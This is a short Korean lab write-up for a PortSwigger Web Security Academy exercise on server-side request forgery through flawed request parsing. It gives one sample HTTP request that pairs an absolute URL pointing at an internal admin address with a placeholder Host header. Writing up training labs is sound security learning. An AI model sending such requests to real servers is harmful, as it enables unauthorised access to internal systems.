# 결함 있는 요청 파싱을 이용한 SSRF

- 원문: [Lab](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

결함 있는 요청 파싱으로 SSRF.

## 풀이

절대 URL + Host 조합 등 파싱 차이를 이용해 내부로 요청을 돌린다.

```
GET http://192.168.0.1/admin HTTP/1.1
Host: VICTIM
```

## 포인트

- 프론트의 비표준 파싱을 악용.
